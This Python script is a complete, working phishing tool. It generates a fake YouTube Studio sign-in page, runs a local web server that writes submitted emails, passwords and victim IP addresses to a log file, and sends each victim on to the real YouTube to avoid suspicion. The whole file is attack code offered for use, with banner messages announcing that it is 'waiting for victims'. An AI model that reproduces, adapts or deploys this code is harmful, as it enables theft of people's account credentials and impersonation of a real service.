import os
import threading
from http.server import HTTPServer, SimpleHTTPRequestHandler
from urllib.parse import urlparse, parse_qs
import json

# --- Configuration by Mr. Sabaz Ali Khan ---
PHISH_FILE = "index.html"
LOG_FILE = "captured_credentials.txt"
PORT = 8080

# Banner Art
BANNER = """
⠀⠀⠀⠀⠀⠀⣀⣠⠤⠶⠶⣖⡛⠛⠿⠿⠯⠭⠍⠉⣉⠛⠚⠛⠲⣄⠀⠀⠀⠀⠀
⠀⠀⢀⡴⠋⠁⠀⡉⠁⢐⣒⠒⠈⠁⠀⠀⠀⠈⠁⢂⢅⡂⠀⠀⠘⣧⠀⠀⠀⠀
⠀⠀⣼⠀⠀⠀⠁⠀⠀⠀⠂⠀⠀⠀⠀⢀⣀⣤⣤⣄⡈⠈⠀⠀⠀⠘⣇⠀⠀⠀
⢠⡾⠡⠄⠀⠀⠾⠿⠿⣷⣦⣤⠀⠀⣾⣋⡤⠿⠿⠿⠿⠆⠠⢀⣀⡒⠼⢷⣄⠀
⣿⠊⠊⠶⠶⢦⣄⡄⠀⢀⣿⠀⠀⠀⠈⠁⠀⠀⠙⠳⠦⠶⠞⢋⣍⠉⢳⡄⠈⣧
⢹⣆⡂⢀⣿⠀⠀⡀⢴⣟⠁⠀⢀⣠⣘⢳⡖⠀⠀⣀⣠⡴⠞⠋⣽⠷⢠⠇⠀⣼
⠀⢻⡀⢸⣿⣷⢦⣄⣀⣈⣳⣆⣀⣤⣭⣴⠚⠛⠉⣹⣧⡴⣾⠋⠀⠀⣘⡼⠃
⠀⢸⡇⢸⣷⣿⣤⣏⣉⣙⣏⣉⣹⣁⣀⣠⣼⣶⡾⠟⢻⣇⡼⠁⠀⠀⣰⠋⠀⠀
⠀⢸⡇⠸⣿⡿⣿⢿⡿⢿⣿⠿⠿⣿⠛⠉⠉⢧⠀⣠⡴⠋⠀⠀⠀⣠⠇⠀⠀⠀
⠀⢸⠀⠀⠹⢯⣽⣆⣷⣀⣻⣀⣀⣿⣄⣤⣴⠾⢛⡉⢄⡢⢔⣠⠞⠁⠀⠀⠀⠀
⠀⢸⠀⠀⠀⠢⣀⠀⠈⠉⠉⠉⠉⣉⣀⠠⣐⠦⠑⣊⡥⠞⠋⠀⠀⠀⠀⠀⠀⠀
⠀⢸⡀⠀⠁⠂⠀⠀⠀⠀⠀⠀⠒⠈⠁⣀⡤⠞⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠙⠶⢤⣤⣤⣤⣤⡤⠴⠖⠚⠛⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""

print(BANNER)
print("[-] Phishing Tool coded by Cyber Security Engineer Mr. Sabaz Ali Khan")
print(f"[-] Server starting on http://127.0.0.1:{PORT}")
print("[*] Waiting for victims...")

class PhishHandler(SimpleHTTPRequestHandler):
    def do_GET(self):
        # Serve the fake login page
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        with open(PHISH_FILE, 'r', encoding='utf-8') as f:
            self.wfile.write(f.read().encode('utf-8'))

    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        # Parse the data
        parsed_data = parse_qs(post_data.decode('utf-8'))
        
        email = parsed_data.get('email', [''])[0]
        password = parsed_data.get('password', [''])[0]
        
        # Log credentials
        log_entry = f"[{self.client_address[0]}] Email: {email} | Password: {password}\n"
        with open(LOG_FILE, 'a', encoding='utf-8') as f:
            f.write(log_entry)
            
        print(f"[+] Captured: {email} : {password}")
        
        # Redirect to real YouTube to avoid suspicion
        self.send_response(302)
        self.send_header('Location', 'https://www.youtube.com/')
        self.end_headers()
        self.wfile.write(b"Redirecting to YouTube...")

def create_phish_page():
    """Creates a fake YouTube Studio Login Page"""
    html_content = """
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Sign in - YouTube Studio</title>
        <style>
            body { font-family: 'Roboto', Arial, sans-serif; background-color: #fff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
            .container { text-align: center; width: 350px; }
            .logo { width: 75px; margin-bottom: 20px; }
            h1 { font-size: 24px; font-weight: normal; margin-bottom: 10px; }
            p { color: #666; margin-bottom: 30px; }
            input[type="email"], input[type="password"] {
                width: 100%; padding: 15px; margin-bottom: 15px; border: 1px solid #ddd; border-radius: 4px; box-sizing: border-box; font-size: 16px;
            }
            button {
                width: 100%; padding: 12px; background-color: #007bff; color: white; border: none; border-radius: 4px; font-size: 16px; cursor: pointer;
            }
            button:hover { background-color: #0056b3; }
            .footer { margin-top: 20px; font-size: 12px; color: #999; }
        </style>
    </head>
    <body>
        <div class="container">
            <!-- Fake YouTube Logo -->
            <img src="https://upload.wikimedia.org/wikipedia/commons/b/b8/YouTube_Logo_2017.svg" alt="YouTube" class="logo">
            <h1>Sign in</h1>
            <p>to continue to YouTube Studio</p>
            
            <form action="/" method="POST">
                <input type="email" name="email" placeholder="Email or phone" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Next</button>
            </form>
            <div class="footer">
                <a href="#">Forgot password?</a>
            </div>
        </div>
    </body>
    </html>
    """
    with open(PHISH_FILE, 'w', encoding='utf-8') as f:
        f.write(html_content)

if __name__ == "__main__":
    create_phish_page()
    
    server = HTTPServer(('0.0.0.0', PORT), PhishHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[-] Server stopped.")
        server.shutdown()